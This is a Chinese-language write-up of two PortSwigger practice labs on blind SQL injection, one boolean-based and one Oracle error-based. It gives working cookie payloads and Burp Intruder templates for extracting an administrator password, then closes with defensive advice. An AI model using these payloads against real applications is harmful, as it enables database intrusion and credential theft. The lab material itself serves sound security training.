# SQL 注入盲注实战：布尔盲注与报错盲注

**测试平台**：PortSwigger Web Security Academy

**靶场难度**：PRACTITIONER (中级)

**测试时间**：2026年12月

**测试工具**：Burp Suite (Repeater, Intruder)

## 实验 1：带条件响应的布尔盲注 (Lab 7)

### 1.1 漏洞描述

网站使用 Cookie 中的 `TrackingId` 字段进行追踪。后端直接将该字段拼接到 SQL 查询中，且查询结果没有直接回显。但页面在查询为真时会显示 `Welcome back`，为假时消失。攻击者可利用此布尔状态差异，通过自动化爆破逐字推断出管理员密码。

### 1.2 复现步骤

1. **验证漏洞**：修改 Cookie：

   - 真：`TrackingId=ONfaVdnkLJAMeRvq' AND '1'='1` -> 页面显示 `Welcome back`。
     ![验证漏洞](../images/lab7-true.png)

   - 假：`TrackingId=ONfaVdnkLJAMeRvq' AND '1'='2` -> `Welcome back` 消失。

   ![验证漏洞](../images/lab7-false.png)

2. **确认密码长度**：

   - Payload：`TrackingId=ONfaVdnkLJAMeRvq' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')=20-- `
   - 不断修改数字，当 `Welcome back` 出现时，确认密码长度为 20。

   ![密码长度](../images/lab7-password-length.png)

3. **自动化爆破**：

   - 将请求发送至 Intruder。
   - Payload 模板：`TrackingId=ONfaVdnkLJAMeRvq' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'), §1§, 1)='§a§'-- -`
   - 攻击类型：**Cluster bomb**（集束炸弹）。
   - Payload 1：Numbers (1-20)。
   - Payload 2：Simple list (a-z, 0-9)。
   - 点击 Start attack，观察 **Response received** 列，长度异常（包含 Welcome back）的行即为正确字符。

![自动化爆破](../images/lab7-StartAttack.png)

### 1.3 结果与截图

- 管理员账号：`administrator`
- 提取密码：`lcgxnh8xlfruj4vo07m`
- 通关截图：
  ![Lab 7 爆破截图](../images/lab7-boolean-blind.png)
  ![Lab 7 通关截图](../images/lab7-solved.png)



## ## 2：带条件错误的报错盲注 (Lab 8)

### 2.1 漏洞描述

同样的 `TrackingId` 注入点，但这次无论条件真假，页面回显没有任何差异（连 `Welcome back` 都没了）。后端环境为 Oracle 数据库。我们需要利用 `CASE WHEN` 语法，当条件成立时强制触发除零错误（`1/0`），通过 500 状态码来推断数据。

### 2.2 复现步骤

1. **测试注入点**：

   - `TrackingId=eZOCPEtDoBIDo64Z'` -> 页面返回 500 报错。
     ![复现](../images/lab8-error.png)
   - `TrackingId=eZOCPEtDoBIDo64Z'||(SELECT '' FROM dual)||'` -> 页面返回 200 正常，说明闭合成功且语法无误。

   ![复现](../images/lab8-true.png)

2. **构造报错逻辑**：

   - 发送：`TrackingId=eZOCPEtDoBIDo64Z'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` -> 页面 500。
   - 发送：`TrackingId=eZOCPEtDoBIDo64Z'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` -> 页面 200。
   - *(原理解释：利用 Oracle 的 `||` 拼接符，如果条件成立，执行 `TO_CHAR(1/0)` 触发致命错误，导致 HTTP 500。)*

   ![确认密码长度](../images/lab8-password-length.png)

3. **自动化爆破**：

   - 将请求发送至 Intruder。
   - Payload 模板：`TrackingId=eZOCPEtDoBIDo64Z'||(SELECT CASE WHEN (SUBSTR(password,§1§,1)='§a§') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`
   - 攻击类型：**Cluster bomb**。
   - Payload 1：Numbers (1-20)，Payload 2：a-z, 0-9。
   - 观察 **Status code** 列，只要是 500 状态码，就说明字符猜对了！

![自动化爆破](../images/lab8-StartAttack.png)

### 2.3 结果与截图

- 管理员账号：`administrator`
- 提取密码：`jqll6smmbssjws2teiut`
- 通关截图：
  ![Lab 8 报错截图](../images/lab8-error-blind.png)
  ![Lab 8 通关截图](../images/lab8-solved.png)



---

## 🛡️ 开发者视角：盲注的防御与思考

作为开发人员，针对盲注漏洞，除了常规的**参数化查询（预编译）**这道绝对防线外，还需要注意以下两点：

1. **统一错误处理（防止报错盲注）**：
   - 在 Lab 8 中，攻击者是通过 HTTP 500 状态码来获取信息的。生产环境中应全局捕获异常，对用户展示统一的友好错误页面，绝不能把数据库的报错堆栈直接抛给前端。
2. **频率限制与监控（防止自动化盲注）**：
   - 盲注的本质是成百上千次的自动化请求。在网关层（如 Nginx 或 WAF）应对单一 IP 或单一 Cookie（如 TrackingId）设置严格的**速率限制（Rate Limiting）**。如果同一个 Cookie 在一秒内发起几十次请求，应直接封禁。

---

## 💡 今日避坑心得

1. **千万别手敲盲注**：20 位密码加上各种字符组合，手动敲会崩溃。必须熟练掌握 Burp Intruder 的 Cluster bomb 模式。
2. **严格核对 Payload 括号**：盲注的语法嵌套极深，漏掉一个括号，连正常页面都会报错，导致真假难辨。建议先在记事本写好，用 Repeater 验证没问题后再放 Intruder 里跑。
3. **注意空格转义**：Cookie 中的空格有时会被转义。在 Payload 中可以使用内联注释 `/ ** /` 来代替空格（如 `SUBSTR/**/(...)` ），或者统一使用 `+` 和 `%20`。
